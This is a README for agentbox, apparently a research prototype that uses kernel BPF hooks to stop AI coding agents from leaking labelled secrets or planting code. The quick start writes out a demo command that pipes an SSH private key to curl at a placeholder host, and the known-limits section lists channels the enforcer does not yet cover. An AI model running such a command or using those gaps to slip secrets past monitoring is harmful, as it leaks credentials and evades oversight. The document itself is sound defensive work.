# agentbox: keeping secrets from leaving through an AI agent

agentbox is a Linux kernel enforcer (BPF LSM) for AI coding agents. It labels
secret files, follows those labels through everything the agent's process tree
does (scripts, copies, encodings, background processes), and blocks a step when
a labelled secret is about to leave the machine or when the agent plants code
that something else will run later.

Labels alone block too much: any step that has read a secret is stopped, even
if what it sends does not depend on the secret. The **twin** fixes that. When
the kernel blocks a step, the step is run again in two copies, one with the
real secrets and one with format-preserving fakes, and only bytes that are the
same in both copies are allowed out.

It is agent-agnostic: it wraps any command (`claude`, `codex`, `aider`, a
plain shell) and needs no changes to the agent.

> **Status: research prototype.** Results, including where agentbox loses to
> other systems, are in [`docs/report/update-2026-12-02.md`](docs/report/update-2026-12-02.md)
> and [`eval/results/ext/summary.md`](eval/results/ext/summary.md).

## Safety first

- **Run it only on a disposable test machine or VM.** The BPF hooks are
  system-wide, enabling BPF LSM needs a kernel boot parameter and a reboot,
  and the evaluation runs real attacks as root.
- All secrets in the evaluation are fakes, and all "attacker" servers are
  local listeners or containers on an internal network. Nothing is sent to the
  internet.

## Requirements

| What | Version used | Needed for |
|---|---|---|
| Linux with BPF LSM enabled | Ubuntu 24.04, kernel 6.8 | everything that loads agentbox |
| clang, libbpf-dev, libelf-dev, zlib1g-dev, make | Ubuntu 24.04 packages | building `enforcer/` |
| python3 (3.12), python3-yaml, curl, git, openssl, iproute2 | Ubuntu 24.04 packages | the evaluation harness |
| Docker | 29.x | external benchmarks (`eval/ext/`) |
| Competitor systems and datasets | see [`eval/ext/README.md`](eval/ext/README.md) | comparisons |

To build and work in a container (also on a Mac), see
[`docs/docker.md`](docs/docker.md).

Check BPF LSM:

```sh
cat /sys/kernel/security/lsm        # must contain "bpf"
```

If it does not, add `bpf` to the `lsm=` list in `GRUB_CMDLINE_LINUX`
(for example `lsm=lockdown,capability,landlock,yama,apparmor,bpf`), run
`sudo update-grub` and reboot.

## Quick start

```sh
make -C enforcer
# Run any agent (or a shell) inside an agentbox session:
sudo WORKSPACE=$PWD ./enforcer/agentbox \
     --policy enforcer/policy/default.policy \
     --log /tmp/agentbox.jsonl -- bash
```

Inside that shell, try `cat ~/.ssh/id_rsa | curl -d @- http://<some-host>/`.
The connection is refused with `EPERM`, and `/tmp/agentbox.jsonl` records
which rule fired. See [`enforcer/README.md`](enforcer/README.md) for labels,
rules and policy syntax.

Smallest end-to-end check of the evaluation (a few minutes, needs root):

```sh
sudo python3 eval/attacks/run_suite.py --suite attacks --modes none,agentbox
sudo python3 eval/attacks/run_suite.py --suite benign  --modes none,agentbox
```

Expected: all 24 attacks succeed under `none` and none under `agentbox`;
9 of 10 benign tasks pass under `agentbox` (B9 is a known false positive:
it sends an API key to an external API, which is exactly what rule R1 forbids).

## Repository map

| Path | What |
|---|---|
| `enforcer/` | agentbox: BPF programs, loader (C, libbpf), policies. [README](enforcer/README.md) |
| `eval/attacks/` | harness, own suites (attacks, benign, credentials, CredFlow, weak-spot tests), suite runner |
| `eval/twin/` | the twin: transactional steps, re-run with fakes, broker. [README](eval/twin/README.md) |
| `eval/baselines/` | tool-call filter, AgentTrust adapter, ActPlane policies |
| `eval/ext/` | external benchmarks in containers: AgentTrust scenarios, RedCode-Exec, BashArena. [README](eval/ext/README.md) |
| `eval/agent/` | real-agent runs (a model proposes shell commands, the harness executes them) |
| `eval/swebench/`, `eval/bench/` | benign SWE-bench trajectory replay; per-operation overhead |
| `eval/results/` | raw results (CSV, per-case logs) and generated tables |
| `docs/research/` | design spec (`primitives.md`), threat map, evaluation scope and fairness rules |
| `docs/report/` | progress report and figures |
| `notes.md` | running log: every decision, problem, fix and host change |
| `harness/`, `scripts/`, `data/`, `env/`, `research/` | earlier phase of the course project (Docker vs gVisor workload characterization) |

## Reproducing the results

[`eval/README.md`](eval/README.md) lists every experiment with its command,
run time and output location. In short:

| Experiment | Command | Machine |
|---|---|---|
| Own attack, benign and credential suites | `eval/attacks/run_suite.py` | any BPF LSM VM, 2 vCPU / 4 GB is enough |
| CredFlow (418 credential cases) and twin variants | `eval/twin/run_all.sh` | same, plus `eval/twin/netns.sh up` |
| AgentTrust scenarios, RedCode-Exec | `eval/ext/run_ext.py` | same, plus Docker |
| BashArena / MonitoringBench replay | `eval/ext/run_basharena.py` | 4+ cores, 16 GB, Docker |
| Tables | `eval/twin/analyze_credflow.py`, `eval/ext/analyze_ext.py`, `eval/ext/analyze_basharena.py` | any |

Every competitor runs in its strongest documented configuration, on the same
cases and machine, and a run where a system did not start counts as invalid,
never as blocked. The rules are in [`docs/research/eval-scope.md`](docs/research/eval-scope.md).

## Known limits

- agentbox does not yet stop a secret that a command prints into its output,
  which then reaches the model's context. This is the largest measured gap.
- One-bit leaks (a step that reveals a yes/no fact about a secret) usually
  pass the twin.
- Files that are not on the secret list are not protected; the list is policy
  (`enforcer/policy/`).
- Not hooked yet: UDP `sendmsg` without `connect`, `io_uring` network
  operations, memfd exec.
